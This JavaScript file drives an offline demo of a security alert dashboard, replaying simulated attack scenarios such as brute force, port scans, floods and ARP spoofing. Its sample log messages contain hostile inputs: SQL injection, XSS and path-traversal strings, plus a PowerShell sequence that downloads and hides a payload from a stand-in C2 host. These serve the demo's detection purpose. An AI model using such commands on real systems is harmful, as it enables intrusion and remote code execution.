/* INFERNO online demo.
   Runs the real dashboard in the browser without a server. The scenarios below
   were captured from the project's own attack simulator. Every address is an
   example or private address, and nothing here inspects or blocks real traffic. */
(() => {
const SCENARIOS = [
 {
  "title": "SSH/Auth Brute Force",
  "severity": "Critical",
  "category": "Brute Force",
  "rule_id": "DET-001",
  "destination_ip": "10.0.0.1",
  "events": [
   {
    "source": "auth-log",
    "destination_ip": "10.0.0.1",
    "protocol": "TCP",
    "dest_port": 22,
    "event_type": "auth_failed",
    "severity": "Medium",
    "message": "Failed password for root from {ip} port 50007 ssh2"
   },
   {
    "source": "auth-log",
    "destination_ip": "10.0.0.1",
    "protocol": "TCP",
    "dest_port": 22,
    "event_type": "auth_failed",
    "severity": "Medium",
    "message": "Failed password for root from {ip} port 50014 ssh2"
   },
   {
    "source": "auth-log",
    "destination_ip": "10.0.0.1",
    "protocol": "TCP",
    "dest_port": 22,
    "event_type": "auth_failed",
    "severity": "Medium",
    "message": "Failed password for root from {ip} port 50021 ssh2"
   },
   {
    "source": "auth-log",
    "destination_ip": "10.0.0.1",
    "protocol": "TCP",
    "dest_port": 22,
    "event_type": "auth_failed",
    "severity": "Medium",
    "message": "Failed password for root from {ip} port 50028 ssh2"
   },
   {
    "source": "auth-log",
    "destination_ip": "10.0.0.1",
    "protocol": "TCP",
    "dest_port": 22,
    "event_type": "auth_failed",
    "severity": "Medium",
    "message": "Failed password for root from {ip} port 50035 ssh2"
   },
   {
    "source": "auth-log",
    "destination_ip": "10.0.0.1",
    "protocol": "TCP",
    "dest_port": 22,
    "event_type": "auth_failed",
    "severity": "Medium",
    "message": "Failed password for root from {ip} port 50042 ssh2"
   }
  ]
 },
 {
  "title": "Network Port Scan",
  "severity": "High",
  "category": "Reconnaissance",
  "rule_id": "DET-002",
  "destination_ip": "10.0.0.14",
  "events": [
   {
    "source": "attack-simulator",
    "destination_ip": "10.0.0.14",
    "protocol": "TCP",
    "dest_port": 22,
    "event_type": "port_scan",
    "severity": "High",
    "message": "Port scan pattern detected: {ip} probed port 22 on gateway-01"
   },
   {
    "source": "attack-simulator",
    "destination_ip": "10.0.0.14",
    "protocol": "TCP",
    "dest_port": 80,
    "event_type": "port_scan",
    "severity": "High",
    "message": "Port scan pattern detected: {ip} probed port 80 on gateway-01"
   },
   {
    "source": "attack-simulator",
    "destination_ip": "10.0.0.14",
    "protocol": "TCP",
    "dest_port": 443,
    "event_type": "port_scan",
    "severity": "High",
    "message": "Port scan pattern detected: {ip} probed port 443 on gateway-01"
   },
   {
    "source": "attack-simulator",
    "destination_ip": "10.0.0.14",
    "protocol": "TCP",
    "dest_port": 3389,
    "event_type": "port_scan",
    "severity": "High",
    "message": "Port scan pattern detected: {ip} probed port 3389 on gateway-01"
   },
   {
    "source": "attack-simulator",
    "destination_ip": "10.0.0.14",
    "protocol": "TCP",
    "dest_port": 8080,
    "event_type": "port_scan",
    "severity": "High",
    "message": "Port scan pattern detected: {ip} probed port 8080 on gateway-01"
   }
  ]
 },
 {
  "title": "DoS / Traffic Flood",
  "severity": "Critical",
  "category": "Denial of Service",
  "rule_id": "DET-003",
  "destination_ip": "10.0.0.25",
  "events": [
   {
    "source": "attack-simulator",
    "destination_ip": "10.0.0.25",
    "protocol": "TCP",
    "dest_port": 80,
    "event_type": "syn_flood",
    "severity": "Critical",
    "message": "TCP SYN flood: 850 SYN packets without ACK in 5s"
   },
   {
    "source": "attack-simulator",
    "destination_ip": "10.0.0.25",
    "protocol": "ICMP",
    "dest_port": null,
    "event_type": "icmp_flood",
    "severity": "Critical",
    "message": "ICMP flood: 400 echo requests in 3s"
   },
   {
    "source": "attack-simulator",
    "destination_ip": "10.0.0.25",
    "protocol": "UDP",
    "dest_port": 53,
    "event_type": "udp_flood",
    "severity": "Critical",
    "message": "UDP flood: 1200 datagrams in 5s"
   }
  ]
 },
 {
  "title": "Web Application Attack",
  "severity": "Critical",
  "category": "Web Attack",
  "rule_id": "DET-004",
  "destination_ip": "10.0.0.25",
  "events": [
   {
    "source": "waf-gateway",
    "destination_ip": "10.0.0.25",
    "protocol": "TCP",
    "dest_port": 80,
    "event_type": "sql_injection",
    "severity": "Critical",
    "message": "SQL injection pattern in request to /login.php: ' OR '1'='1"
   },
   {
    "source": "waf-gateway",
    "destination_ip": "10.0.0.25",
    "protocol": "TCP",
    "dest_port": 80,
    "event_type": "xss_attempt",
    "severity": "Critical",
    "message": "Cross-site scripting pattern in request to /search?q=<script>alert(1)</script>"
   },
   {
    "source": "waf-gateway",
    "destination_ip": "10.0.0.25",
    "protocol": "TCP",
    "dest_port": 80,
    "event_type": "path_traversal",
    "severity": "Critical",
    "message": "Path traversal pattern in request to /download?file=../../etc/passwd"
   }
  ]
 },
 {
  "title": "DNS Tunnelling / Exfiltration",
  "severity": "Medium",
  "category": "Data Exfiltration",
  "rule_id": "DET-005",
  "destination_ip": "8.8.8.8",
  "events": [
   {
    "source": "dns-server",
    "destination_ip": "8.8.8.8",
    "protocol": "UDP",
    "dest_port": 53,
    "event_type": "dns_query",
    "severity": "Medium",
    "message": "High-entropy subdomain query detected: a3f8c920.exfil-demo.example"
   },
   {
    "source": "dns-server",
    "destination_ip": "8.8.8.8",
    "protocol": "UDP",
    "dest_port": 53,
    "event_type": "dns_query",
    "severity": "Medium",
    "message": "High-entropy subdomain query detected: 1b7e4d6a.exfil-demo.example"
   },
   {
    "source": "dns-server",
    "destination_ip": "8.8.8.8",
    "protocol": "UDP",
    "dest_port": 53,
    "event_type": "dns_query",
    "severity": "Medium",
    "message": "High-entropy subdomain query detected: f9b3c1a2.exfil-demo.example"
   },
   {
    "source": "dns-server",
    "destination_ip": "8.8.8.8",
    "protocol": "UDP",
    "dest_port": 53,
    "event_type": "dns_query",
    "severity": "Medium",
    "message": "High-entropy subdomain query detected: 7d2e0b55.exfil-demo.example"
   }
  ]
 },
 {
  "title": "Suspicious Endpoint Execution",
  "severity": "High",
  "category": "Execution",
  "rule_id": "DET-006",
  "destination_ip": "10.0.0.5",
  "events": [
   {
    "source": "endpoint-agent",
    "destination_ip": "10.0.0.5",
    "protocol": null,
    "dest_port": null,
    "event_type": "process_execution",
    "severity": "High",
    "message": "Suspicious PowerShell execution [1/3]: powershell.exe -NoProfile -ExecutionPolicy Bypass"
   },
   {
    "source": "endpoint-agent",
    "destination_ip": "10.0.0.5",
    "protocol": null,
    "dest_port": null,
    "event_type": "process_execution",
    "severity": "High",
    "message": "Suspicious PowerShell execution [2/3]: Invoke-WebRequest http://malicious-c2.local/payload.ps1"
   },
   {
    "source": "endpoint-agent",
    "destination_ip": "10.0.0.5",
    "protocol": null,
    "dest_port": null,
    "event_type": "process_execution",
    "severity": "High",
    "message": "Suspicious PowerShell execution [3/3]: Start-Process -FilePath 'payload.exe' -WindowStyle Hidden"
   }
  ]
 },
 {
  "title": "C2 / Threat Intel IOC Match",
  "severity": "Critical",
  "category": "Command & Control",
  "rule_id": "DET-007",
  "destination_ip": "192.168.1.10",
  "events": [
   {
    "source": "firewall-gw",
    "destination_ip": "192.168.1.10",
    "protocol": "TCP",
    "dest_port": null,
    "event_type": "ioc_match",
    "severity": "Critical",
    "message": "Inbound connection matched known C2 threat intelligence feed IP: {ip}"
   },
   {
    "source": "firewall-gw",
    "destination_ip": "192.168.1.11",
    "protocol": "TCP",
    "dest_port": null,
    "event_type": "ioc_match",
    "severity": "Critical",
    "message": "Inbound connection matched known C2 threat intelligence feed IP: {ip}"
   },
   {
    "source": "firewall-gw",
    "destination_ip": "192.168.1.12",
    "protocol": "TCP",
    "dest_port": null,
    "event_type": "ioc_match",
    "severity": "Critical",
    "message": "Inbound connection matched known C2 threat intelligence feed IP: {ip}"
   }
  ]
 },
 {
  "title": "ARP Spoofing",
  "severity": "Critical",
  "category": "Man-in-the-Middle",
  "rule_id": "DET-008",
  "destination_ip": "192.168.1.1",
  "events": [
   {
    "source": "attack-simulator",
    "destination_ip": "192.168.1.1",
    "protocol": "ARP",
    "dest_port": null,
    "event_type": "arp_spoof",
    "severity": "Critical",
    "message": "ARP spoofing: {ip} changed from 08:00:27:aa:bb:01 to 08:00:27:cc:dd:02"
   }
  ]
 }
];

const db = { alerts: [], events: [], attackers: new Map(), logs: [], packets: 0, buckets: new Map() };
const IPS = ['203.0.113.14', '198.51.100.23', '203.0.113.66', '198.51.100.87', '203.0.113.91', '198.51.100.142', '203.0.113.177', '198.51.100.205'];
const MIN = 60000, STEP = 5 * MIN;
let nextId = 1, socket = null;

const copy = x => JSON.parse(JSON.stringify(x));
const rand = (lo, hi) => lo + Math.floor(Math.random() * (hi - lo + 1));
const bucket = t => { const k = Math.floor(t / STEP); if (!db.buckets.has(k)) db.buckets.set(k, { packets: 0, events: 0, alerts: 0 }); return db.buckets.get(k); };
const send = (type, data) => { if (socket && socket.onmessage) socket.onmessage({ data: JSON.stringify({ type, data }) }); };

function log(component, action, details, t = Date.now()) {
  db.logs.unshift({ id: nextId++, timestamp: new Date(t).toISOString(), component, level: 'INFO', action, details });
}
function addPackets(n, t = Date.now()) { db.packets += n; bucket(t).packets += n; }

function addEvent(sc, ev, ip, t) {
  const e = { id: nextId++, timestamp: new Date(t).toISOString(), source_ip: ip, raw_meta: null, ...ev, message: ev.message.replaceAll('{ip}', ip) };
  db.events.unshift(e); bucket(t).events++;
  let a = db.attackers.get(ip);
  if (!a) db.attackers.set(ip, a = { ip_address: ip, first_seen: e.timestamp, last_seen: e.timestamp, total_events: 0, total_alerts: 0, attack_types: [], targeted_ports: [], is_blocked: false, blocked_at: null });
  a.last_seen = e.timestamp; a.total_events++;
  if (!a.attack_types.includes(e.event_type)) a.attack_types.push(e.event_type);
  if (e.dest_port != null && !a.targeted_ports.includes(e.dest_port)) a.targeted_ports.push(e.dest_port);
  return e;
}
function addAlert(sc, ip, t) {
  const id = 'ALT-' + rand(0, 0xffffff).toString(16).toUpperCase().padStart(6, '0');
  const al = { id, timestamp: new Date(t).toISOString(), title: sc.title + ' — ' + ip, severity: sc.severity, category: sc.category, source_ip: ip,
    destination_ip: sc.destination_ip, host: 'demo-sensor', rule_id: sc.rule_id, status: 'OPEN', detection_latency_ms: rand(20, 60) / 10, resolved_at: null, response_action: null, analyst_notes: null };
  db.alerts.unshift(al); bucket(t).alerts++; db.attackers.get(ip).total_alerts++;
  log('SIEM', 'ALERT_CREATED', `${id} ${sc.rule_id} (${sc.severity}) from ${ip}`, t);
  return al;
}
function resolve(al, notes) {
  al.analyst_notes = notes;
  if (al.status !== 'RESOLVED') { al.status = 'RESOLVED'; al.resolved_at = new Date().toISOString(); }
  log('ANALYST', 'ALERT_RESOLVED', al.id + ' updated by analyst');
}
function setBlocked(ip, on) {
  const a = db.attackers.get(ip); a.is_blocked = on; a.blocked_at = on ? new Date().toISOString() : null;
  db.alerts.filter(x => x.source_ip === ip).forEach(x => { x.response_action = (on ? 'Blocked ' : 'Unblocked ') + ip + ' (demo)'; });
  log('RESPONSE', on ? 'IP_BLOCKED' : 'IP_UNBLOCKED', ip + ' (demo only, no firewall change)');
}
function summary() {
  const open = db.alerts.filter(a => a.status === 'OPEN').length;
  const lat = db.alerts.reduce((s, a) => s + a.detection_latency_ms, 0) / db.alerts.length / 1000;
  return { open_alerts: open, resolved_alerts: db.alerts.length - open, total_alerts: db.alerts.length, total_events: db.events.length,
    packets_inspected: db.packets, blocked_intrusions: [...db.attackers.values()].filter(a => a.is_blocked).length, mttd_seconds: +lat.toFixed(3) };
}
function analytics() {
  const sev = { Low: 0, Medium: 0, High: 0, Critical: 0 }; db.alerts.forEach(a => sev[a.severity]++);
  const now = Math.floor(Date.now() / STEP), timeline = [];
  for (let k = now - 11; k <= now; k++) timeline.push({ bucket: new Date(k * STEP).toLocaleTimeString('en-GB', { timeZone: 'Asia/Kolkata', hour: '2-digit', minute: '2-digit' }), ...(db.buckets.get(k) || { packets: 0, events: 0, alerts: 0 }) });
  return { severity_distribution: sev, timeline };
}

/* Starting data, spread over the last hour */
const now = Date.now();
for (let m = 58; m >= 0; m--) addPackets(rand(500, 1100), now - m * MIN);
SCENARIOS.forEach((sc, i) => {
  const t = now - (52 - i * 6.5) * MIN;
  sc.events.forEach((ev, n) => addEvent(sc, ev, IPS[i], t + n * 1500));
  addAlert(sc, IPS[i], t + (sc.events.length - 1) * 1500);
});
resolve(db.alerts[7], 'Repeated root logins from one address. Source blocked and SSH password login reviewed.');
setBlocked(IPS[0], true);

/* Answer the dashboard's API calls from the data above */
function handle(path, method, body) {
  const p = path.split('?')[0];
  if (p === '/api/alerts') return db.alerts;
  if (p === '/api/events') return db.events.slice(0, 100);
  if (p === '/api/attackers') return [...db.attackers.values()];
  if (p === '/api/system-logs') return db.logs.slice(0, 100);
  if (p === '/api/dashboard/summary') return summary();
  if (p === '/api/analytics') return analytics();
  const m = p.match(/^\/api\/alerts\/([^/]+)(\/resolve)?$/);
  const al = m && db.alerts.find(a => a.id === decodeURIComponent(m[1]));
  if (al && m[2]) { resolve(al, body.analyst_notes); setTimeout(() => { send('alert_update', al); send('summary', summary()); }); return al; }
  if (al) return { alert: al, attacker: db.attackers.get(al.source_ip), related_events: db.events.filter(e => e.source_ip === al.source_ip).slice(0, 15) };
  if (p.startsWith('/api/response/')) {
    const on = p.endsWith('/block');
    setBlocked(body.ip_address, on); setTimeout(() => send('summary', summary()));
    return { message: `Demo: ${body.ip_address} marked as ${on ? 'blocked' : 'unblocked'}. No firewall was changed.` };
  }
  return null;
}
window.fetch = async (path, opts = {}) => {
  const data = handle(String(path), opts.method || 'GET', opts.body ? JSON.parse(opts.body) : null);
  return new Response(JSON.stringify(data ? copy(data) : { detail: 'Not available in the demo' }), { status: data ? 200 : 404 });
};
window.WebSocket = class {
  constructor() { socket = this; this.readyState = 1; setTimeout(() => this.onopen && this.onopen()); }
  send() {}
  close() {}
};

/* Sample packet counter */
const proto = { tcp: 0, udp: 0, icmp: 0, arp: 0 };
setInterval(() => {
  const n = rand(30, 90); addPackets(n);
  proto.tcp += Math.round(n * .7); proto.udp += Math.round(n * .25); proto.icmp += rand(0, 2); proto.arp += rand(0, 1);
  send('packets', { total: db.packets, interface: 'demo', rate_pps: (n / 3).toFixed(1), ...proto });
}, 3000);

document.addEventListener('DOMContentLoaded', () => {
  /* Replay one attack scenario from a new example address */
  const btn = document.querySelector('#demo-attack');
  let turn = 0;
  btn.onclick = () => {
    const sc = SCENARIOS[turn++ % SCENARIOS.length];
    let ip; do { ip = '192.0.2.' + rand(2, 250); } while (db.attackers.has(ip));
    btn.disabled = true;
    sc.events.forEach((ev, n) => setTimeout(() => {
      send('event', addEvent(sc, ev, ip, Date.now()));
      if (n === sc.events.length - 1) { send('alert', addAlert(sc, ip, Date.now())); btn.disabled = false; }
      send('attacker', db.attackers.get(ip)); send('summary', summary());
    }, n * 450));
  };
  document.querySelector('a[href="/api/export/csv"]').onclick = e => {
    e.preventDefault();
    const cols = ['id', 'timestamp', 'title', 'severity', 'category', 'source_ip', 'destination_ip', 'rule_id', 'status'];
    const csv = [cols, ...db.alerts.map(a => cols.map(c => a[c]))].map(r => r.map(v => `"${String(v ?? '').replaceAll('"', '""')}"`).join(',')).join('\r\n');
    const a = document.createElement('a'); a.href = URL.createObjectURL(new Blob(['\ufeff' + csv], { type: 'text/csv' })); a.download = 'inferno_demo_alerts.csv'; a.click();
  };
});
})();
